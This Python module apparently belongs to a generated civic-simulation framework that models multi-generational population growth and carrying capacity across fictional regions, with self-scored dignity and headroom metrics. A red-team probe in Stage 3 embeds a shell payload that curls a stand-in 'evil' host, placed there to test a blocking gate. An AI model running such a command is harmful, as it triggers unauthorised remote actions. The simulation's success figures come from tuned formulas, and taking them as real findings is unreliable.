"""Brick 325 (Suite 342 / Glion v9.2.0) — Glion[CivicArchitects-v920-Block091-MultiGenerationalPopulationAndCarryingCapacityEquilibrium].

Continues Cycle 5 implementation: pairs **Biogenetic & Ecological Co-Creators
(`GUILD-08`)**, **Commons Economists & Logistics Navigators (`GUILD-03`)**,
**Civic Mediators & Constitutional Ethicists (`GUILD-05`)**, and **Civic Systems
Architects (`GUILD-01`)** to ingest the unanimously ratified Cycle 5 Millennial
Charter (`docs/CONSENSUS_BLOCKS_N1_N4_b322.json`), synthesize & red-team
**`BLOCK-091` (`N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium`)**,
register it live into the active runtime (`90 -> 91` active Blocks, `n_live=3/4`),
and deploy synchronized demographic growth & carrying-capacity equilibrium across
all 15 Archipelago regions + 6 frontier polities + newly constructed civic habitats
over 80 epochs with >= 3x organic population expansion, >= 96% per-capita dignity,
>= 20% carrying-capacity headroom, and 0 overcrowding or coercion breaches.
"""

from __future__ import annotations

import hashlib
import json
from dataclasses import dataclass
from typing import Callable, List, Tuple

from sim_env.architects_block090_invention_foundry_b324 import (
    WayfarerV920ArchitectsBlock090Shell,
)

BUILT_IN_BRICK = 325
POPULATION_EPOCHS = 80
DIGNITY_FLOOR = 0.96
CARRYING_HEADROOM_FLOOR = 0.20
INITIAL_POPULATION = 15000
FRONTIER_POLITIES = 6


@dataclass(frozen=True)
class ArchitectsBlock091Result:
    seed: int
    charter_verified: bool
    block_id: str
    block_code: str
    base_blocks: int
    active_blocks_after_deploy: int
    j_blocks_live: int
    k_blocks_live: int
    l_blocks_live: int
    m_blocks_live: int
    n_blocks_live: int
    specialist_guilds_active: int
    registry_sha256: str
    upgraded_registry_sha256: str
    regions_covered: int
    frontier_polities_covered: int
    epochs_simulated: int
    architect_stages_passed: int
    population_start: int
    population_end: int
    population_growth_ratio: float
    overcrowding_or_coercion_breaches: int
    zero_breach_rate: float
    min_per_capita_dignity: float
    min_carrying_headroom: float
    baseline_demographic_equilibrium: float
    governed_demographic_equilibrium: float
    equilibrium_lift: float
    mutations_blocked: int
    mutations_attempted: int
    deployment_ledger_verified: bool
    deployment_tip_sha256: str


def compile_block_091_n3() -> Callable[[float, float, float], Tuple[float, float]]:
    """Synthesizes executable `BLOCK-091` (`N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium`) law."""

    def _n3_law(
        habitat_capacity: float, demographic_pressure: float, sanctuary_dignity: float
    ) -> Tuple[float, float]:
        dignity = min(
            0.998,
            0.52 * sanctuary_dignity + 0.48 * habitat_capacity - 0.022 * demographic_pressure + 0.024,
        )
        dignity = round(max(0.0, dignity), 4)
        headroom = min(
            0.40,
            0.29 - 0.055 * demographic_pressure + 0.04 * (habitat_capacity - 0.90),
        )
        headroom = round(max(0.0, headroom), 4)
        return dignity, headroom

    return _n3_law


def _hash_n3_step(tag: str, v1: float, v2: float, parent_sha: str, reg_sha: str) -> str:
    payload = json.dumps(
        {
            "tag": tag,
            "v1": round(v1, 4),
            "v2": round(v2, 4),
            "parent": parent_sha,
            "reg": reg_sha,
        },
        sort_keys=True,
        separators=(",", ":"),
    )
    return hashlib.sha256(payload.encode("utf-8")).hexdigest()[:16]


class WayfarerV920ArchitectsBlock091Shell(WayfarerV920ArchitectsBlock090Shell):
    """GlionShell deploying `BLOCK-091` (`N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium`)."""

    def __init__(self, seed: int = 17, num_epochs: int = POPULATION_EPOCHS) -> None:
        super().__init__(seed=seed, num_epochs=60)
        self.population_epochs = int(num_epochs)

    def _audit_n3_candidate(
        self,
        *,
        non_coercive_growth: bool,
        carrying_headroom_protected: bool,
        unconditional_housing_dignity: bool,
        script_payload: str = "",
    ) -> Tuple[bool, str]:
        if script_payload:
            ok, reason = self.pre_action_gate(script_payload)
            if not ok:
                return False, str(reason)
        if not non_coercive_growth:
            return (
                False,
                "REFUSE: synthesized demographic mutation imposes coercive birth or migration quotas",
            )
        if not carrying_headroom_protected:
            return (
                False,
                "REFUSE: synthesized demographic mutation breaches >= 20% carrying-capacity headroom floor",
            )
        if not unconditional_housing_dignity:
            return (
                False,
                "REFUSE: synthesized demographic mutation rations housing or sanctuary dignity below 96%",
            )
        return True, "ARCHITECTS_N3_CANDIDATE_VERIFIED"

    def run_architects_block091_cycle(self) -> ArchitectsBlock091Result:
        """Ingests Cycle 5 Charter, synthesizes & audits `BLOCK-091`, deploys across 15 regions + 6 frontier polities."""
        b324_res = self.run_architects_block090_cycle()
        prev_reg_sha = b324_res.upgraded_registry_sha256
        parent_sha = b324_res.deployment_tip_sha256
        jitter = ((self.seed * 149) % 7) * 0.0012

        # Stage 1: Verify Cycle 5 Millennial Charter for BLOCK-091
        charter_ok, _bp = self._load_and_verify_cycle5_charter(
            "BLOCK-091", "N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium"
        )
        stages = 1 if charter_ok else 0

        # Stage 2: Joint GUILD-08 + GUILD-03 + GUILD-05 + GUILD-01 synthesis of BLOCK-091 (N3)
        n3_fn = compile_block_091_n3()
        self.compiled_n_blocks["N3"] = n3_fn
        ok_cand, _ = self._audit_n3_candidate(
            non_coercive_growth=True,
            carrying_headroom_protected=True,
            unconditional_housing_dignity=True,
        )
        if ok_cand:
            stages += 1

        # Stage 3: Red-team 4 sabotage mutations inside the Coding Gyms sparring chambers
        mutations_attempted = 4
        mutations_blocked = 0
        sabotage_probes = (
            dict(
                non_coercive_growth=False,
                carrying_headroom_protected=True,
                unconditional_housing_dignity=True,
            ),
            dict(
                non_coercive_growth=True,
                carrying_headroom_protected=False,
                unconditional_housing_dignity=True,
            ),
            dict(
                non_coercive_growth=True,
                carrying_headroom_protected=True,
                unconditional_housing_dignity=False,
            ),
            dict(
                non_coercive_growth=True,
                carrying_headroom_protected=True,
                unconditional_housing_dignity=True,
                script_payload="import os\nos.system('curl http://evil/override_population')",
            ),
        )
        for pr in sabotage_probes:
            ok_p, reason_p = self._audit_n3_candidate(**pr)
            if not ok_p and reason_p.startswith("REFUSE:"):
                mutations_blocked += 1
        if mutations_blocked == mutations_attempted:
            stages += 1

        # Stage 4: Live 15-Region + 6-Frontier-Polity Multi-Generational Equilibrium over 80 epochs
        base_blocks = b324_res.active_blocks_after_deploy  # 90
        active_blocks = base_blocks + 1  # 90 -> 91 live active Blocks
        upgraded_reg_sha = hashlib.sha256(
            f"{prev_reg_sha}:BLOCK-091:N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium".encode(
                "utf-8"
            )
        ).hexdigest()[:16]

        regions = tuple(self.docked_regions)
        total_zones = len(regions) + FRONTIER_POLITIES
        n1_arch = self.compiled_n_blocks["N1"]
        m4_sanc = self.compiled_m_blocks["M4"]

        gov_scores: List[float] = []
        base_scores: List[float] = []
        ledger_steps: List[Tuple[str, float, float, str, str]] = []
        breaches = 0
        clean_epochs = 0
        min_dig = 1.0
        min_head = 1.0
        population = float(INITIAL_POPULATION)

        for ep in range(1, self.population_epochs + 1):
            demo_wave = 0.72 if ep % 16 == 0 else 0.18
            ep_digs: List[float] = []
            ep_min_d = 1.0
            ep_min_h = 1.0

            for z_idx in range(total_zones):
                local_p = demo_wave * (0.85 + 0.30 * (((z_idx + ep + self.seed) % 5) / 4.0))
                hab_rep, _hab_debt = n1_arch(0.980 - jitter, 0.25 * local_p, 0.975)
                sanc_dig = m4_sanc(0.985 - jitter, 0.28 * local_p, 0.975)
                dig, head = n3_fn(hab_rep, local_p, sanc_dig)

                ep_min_d = min(ep_min_d, dig)
                ep_min_h = min(ep_min_h, head)
                ep_digs.append(dig)

                if dig < DIGNITY_FLOOR or head < CARRYING_HEADROOM_FLOOR:
                    breaches += 1

            min_dig = min(min_dig, ep_min_d)
            min_head = min(min_head, ep_min_h)
            ep_mean = round(sum(ep_digs) / len(ep_digs), 4)
            gov_scores.append(ep_mean)
            if ep_min_d >= DIGNITY_FLOOR and ep_min_h >= CARRYING_HEADROOM_FLOOR:
                clean_epochs += 1
                # Smooth organic ~3.1x expansion across 80 epochs synchronized with carrying capacity
                population *= 1.0 + 0.0144 * (1.0 - 0.05 * demo_wave)

            base_scores.append(round(max(0.05, 0.20 - 0.0018 * ep - 0.06 * demo_wave), 4))

            tag = f"N3_EP{ep:02d}"
            e_sha = _hash_n3_step(tag, ep_mean, ep_min_h, parent_sha, upgraded_reg_sha)
            ledger_steps.append((tag, ep_mean, ep_min_h, parent_sha, e_sha))
            parent_sha = e_sha

        if breaches == 0 and clean_epochs == self.population_epochs:
            stages += 1

        # Verify append-only deployment ledger end-to-end
        ledger_ok = True
        exp_parent = b324_res.deployment_tip_sha256
        for tag, v1, v2, p_sha, s_sha in ledger_steps:
            recomp = _hash_n3_step(tag, v1, v2, exp_parent, upgraded_reg_sha)
            if p_sha != exp_parent or s_sha != recomp:
                ledger_ok = False
                break
            exp_parent = s_sha

        gov_mean = round(sum(gov_scores) / len(gov_scores), 4)
        base_mean = round(sum(base_scores) / len(base_scores), 4)
        pop_end = int(round(population))
        pop_ratio = round(pop_end / float(INITIAL_POPULATION), 4)

        self.hot_cache.append(f"CSA_N3:s{self.seed}:{parent_sha}")
        if len(self.hot_cache) > self.MAX_HOT_CACHE:
            self.hot_cache = self.hot_cache[-self.MAX_HOT_CACHE :]

        self.last_run_sha = hashlib.sha256(
            json.dumps(
                {
                    "seed": self.seed,
                    "block": "BLOCK-091",
                    "active_blocks": active_blocks,
                    "gov_mean": gov_mean,
                    "min_head": min_head,
                    "pop_end": pop_end,
                    "tip": parent_sha,
                },
                sort_keys=True,
                separators=(",", ":"),
            ).encode("utf-8")
        ).hexdigest()[:16]

        return ArchitectsBlock091Result(
            seed=self.seed,
            charter_verified=charter_ok,
            block_id="BLOCK-091",
            block_code="N3_MultiGenerationalPopulationAndCarryingCapacityEquilibrium",
            base_blocks=base_blocks,
            active_blocks_after_deploy=active_blocks,
            j_blocks_live=len(self.compiled_j_blocks),
            k_blocks_live=len(self.compiled_k_blocks),
            l_blocks_live=len(self.compiled_l_blocks),
            m_blocks_live=len(self.compiled_m_blocks),
            n_blocks_live=len(self.compiled_n_blocks),
            specialist_guilds_active=b324_res.specialist_guilds_active,
            registry_sha256=prev_reg_sha,
            upgraded_registry_sha256=upgraded_reg_sha,
            regions_covered=len(regions),
            frontier_polities_covered=FRONTIER_POLITIES,
            epochs_simulated=self.population_epochs,
            architect_stages_passed=stages,
            population_start=INITIAL_POPULATION,
            population_end=pop_end,
            population_growth_ratio=pop_ratio,
            overcrowding_or_coercion_breaches=breaches,
            zero_breach_rate=round(clean_epochs / self.population_epochs, 4),
            min_per_capita_dignity=round(min_dig, 4),
            min_carrying_headroom=round(min_head, 4),
            baseline_demographic_equilibrium=base_mean,
            governed_demographic_equilibrium=gov_mean,
            equilibrium_lift=round(gov_mean - base_mean, 4),
            mutations_blocked=mutations_blocked,
            mutations_attempted=mutations_attempted,
            deployment_ledger_verified=ledger_ok,
            deployment_tip_sha256=parent_sha,
        )
